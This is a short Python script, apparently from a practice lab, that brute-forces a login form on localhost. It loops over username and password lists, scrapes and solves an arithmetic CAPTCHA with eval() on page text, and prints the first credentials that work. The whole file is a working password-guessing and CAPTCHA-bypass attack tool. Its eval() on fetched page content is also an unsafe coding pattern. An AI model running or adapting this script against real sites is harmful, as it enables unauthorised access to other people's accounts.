import requests, time
from bs4 import BeautifulSoup

with open('usernames.txt') as ufile:
    usernames = [u.strip() for u in ufile]
with open('testpwlist.txt') as pfile:
    passwords = [p.strip() for p in pfile]

session = requests.Session()
count = 1

for username in usernames:
    for password in passwords:
        # Get CAPTCHA from form
        resp = session.get("http://localhost:34224/")
        soup = BeautifulSoup(resp.text, 'html.parser')
        captcha_label = soup.find(string=lambda t: "CAPTCHA:" in t)
        captcha_expr = captcha_label.strip().split("CAPTCHA:")[1].split("=")[0].strip()
        captcha_answer = str(eval(captcha_expr))  # ⚠️ Only safe here because it's a controlled lab!

        # Submit login
        r = session.post("http://localhost:34224/", data={
            'username': username,
            'password': password,
            'captcha': captcha_answer
        })

        if 'Invalid' not in r.text and 'CAPTCHA failed' not in r.text:
            print(f"✅ Found → {username} / {password}")
            exit()
        else:
            print(f"{count}. ❌ {username} / {password}")
        count += 1
        time.sleep(0.5)
